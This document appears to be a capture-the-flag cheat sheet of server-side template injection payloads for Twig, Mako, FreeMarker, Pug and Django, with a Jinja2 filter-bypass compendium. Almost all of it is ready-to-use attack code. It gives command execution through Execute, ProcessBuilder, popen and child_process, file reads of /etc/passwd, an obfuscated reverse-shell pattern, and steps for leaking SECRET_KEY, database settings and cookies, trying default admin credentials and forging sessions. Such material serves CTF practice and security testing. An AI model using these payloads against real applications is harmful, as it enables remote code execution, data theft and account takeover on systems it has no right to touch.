# Other Template Engines + Filter Bypass

## Twig exploitation (PHP)

The Twig version dictates the exploitation approach:
```
# Twig 1.x (older versions, direct RCE)
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# Twig 2.x/3.x (stricter sandbox)
{{['id']|filter('system')}}
{{['cat /flag.txt']|filter('system')}}
```

## Mako (Python)
```
${__import__('os').popen('cat /flag.txt').read()}
```

## FreeMarker (Java) — full exploitation chain

FreeMarker is the most common Java template engine (widely used with Spring Boot/MVC). The core of exploitation is the `?new()` built-in.

### Detection

```
${7*7}        → returns 49 → possibly FreeMarker or EL
<#assign x=7*7>${x}  → returns 49 → confirms FreeMarker
${.version}   → returns the FreeMarker version number
```

### RCE method 1: Execute class (most direct)

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag.txt")}
```

One-liner form:
```
${"freemarker.template.utility.Execute"?new()("cat /flag.txt")}
```

### RCE method 2: ObjectConstructor + ProcessBuilder

```
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
<#assign pb=oc("java.lang.ProcessBuilder", ["cat","/flag.txt"])>
<#assign proc=pb.start()>
<#assign is=proc.getInputStream()>
<#assign isr=oc("java.io.InputStreamReader", is)>
<#assign br=oc("java.io.BufferedReader", isr)>
${br.readLine()}
```

Read multi-line output:
```
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
<#assign rt=oc("java.lang.Runtime")>
<#assign proc=rt.getRuntime().exec(["sh","-c","cat /flag.txt"])>
<#assign is=proc.getInputStream()>
<#assign sc=oc("java.util.Scanner", is)>
${sc.useDelimiter("\\A").next()}
```

### RCE method 3: JythonRuntime (if Jython is on the classpath)

```
<#assign jr="freemarker.template.utility.JythonRuntime"?new()>
<@jr>import os; os.system("cat /flag.txt")</@jr>
```

### Method 4: file read (no RCE required)

```
<#assign file=object?api.class.forName("java.io.File").getConstructor(object?api.class.forName("java.lang.String")).newInstance("/etc/passwd")>
<#assign sc=object?api.class.forName("java.util.Scanner").getConstructor(object?api.class.forName("java.io.File")).newInstance(file)>
${sc.useDelimiter("\\A").next()}
```

### Bypassing the sandbox / restrictions

If `?new()` is disabled:
```
# Use the ?api built-in (requires api_builtin_enabled=true)
${"".class.forName("java.lang.Runtime").getMethod("exec","".class).invoke("".class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"cat /flag.txt")}

# Use ObjectWrapper
<#assign classLoader=object?api.class.getClassLoader()>
```

If `<#assign>` is filtered:
```
# Use ${} inline expressions (no assign needed)
${"freemarker.template.utility.Execute"?new()("id")}
```

### FreeMarker cheat sheet

| Goal | Payload |
|------|---------|
| Version probe | `${.version}` |
| RCE (concise) | `${"freemarker.template.utility.Execute"?new()("id")}` |
| RCE (assign) | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| Read file | Run cat via ProcessBuilder |
| Reverse shell | `${ex("bash -c {echo,BASE64}|{base64,-d}|bash")}` |

## Pug (Node.js)
```
#{function(){localLoad=global.process.mainModule.constructor._load;sh=localLoad("child_process").execSync('cat /flag.txt').toString();return sh}()}
```

## Django
Django templates are limited (no method calls), but:
```
{{flag}}                    <- direct access to context variables
{{settings.SECRET_KEY}}     <- settings information
{{settings.DATABASES}}      <- database configuration
{{debug}}                   <- debug information
```
Django does not support RCE; if the flag isn't in the context, switch to a different attack surface.

### Django deep-dive exploitation (no RCE, but can leak a lot of information)

**Step 1: enumerate context variables** (highest priority)
```
{{flag}}  {{FLAG}}  {{secret}}  {{key}}  {{password}}
{{user}}  {{admin}}  {{token}}  {{session}}
```

**Step 2: request-object information disclosure**
```
{{request.META}}                     <- all environment variables (including SECRET_KEY, database passwords, etc.)
{{request.META.SECRET_KEY}}          <- read SECRET_KEY directly
{{request.user}}                     <- current user
{{request.session.items}}            <- session contents
{{request.resolver_match}}           <- URL routing information
{{request.COOKIES}}                  <- all cookies
```

**Step 3: the settings object**
```
{{settings.DEBUG}}                   <- whether debug is enabled
{{settings.SECRET_KEY}}              <- signing key
{{settings.DATABASES}}               <- database connection information
{{settings.INSTALLED_APPS}}          <- list of installed apps
{{settings.ROOT_URLCONF}}            <- URL configuration module path
{{settings.TEMPLATES}}               <- template configuration
```

**Step 4: the 404 page when DEBUG=True**
- Visit a nonexistent URL → the Django debug page shows every URL route
- This can reveal hidden paths like `/admin/` and `/api/`

**Step 5: if the flag isn't in a template variable**
- Found `/admin/` → try default credentials admin:admin, admin:password
- Use `{{settings.SECRET_KEY}}` to forge a session → escalate to admin
- Use `{{settings.DATABASES}}` to get database info → try reading the database directly
- Found other endpoints/APIs → there may be a more serious vulnerability (SQLi, file read, etc.)

---

# Filter Bypass Compendium

## Underscore `_` is filtered
```
{{config|attr('\x5f\x5fclass\x5f\x5f')}}
{{config|attr('__class__')}}
{{lipsum|attr(request.args.a)}}&a=__globals__
```

## Dot `.` is filtered
```
{{config['__class__']['__init__']['__globals__']}}
{{config|attr('__class__')|attr('__init__')|attr('__globals__')}}
```

## Parentheses `()` are filtered
```
Use a Jinja2 filter chain instead of method calls
```
## Quotes `' "` are filtered
```
{{config|attr(request.args.a)}}&a=__class__
{{config|attr(request.cookies.a)}}  (Cookie: a=__class__)
```

## Keywords (config/class/import) are filtered
```
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
```

## Digits are filtered
```
Use the |length filter: ''|length returns 0, 'a'|length returns 1
```
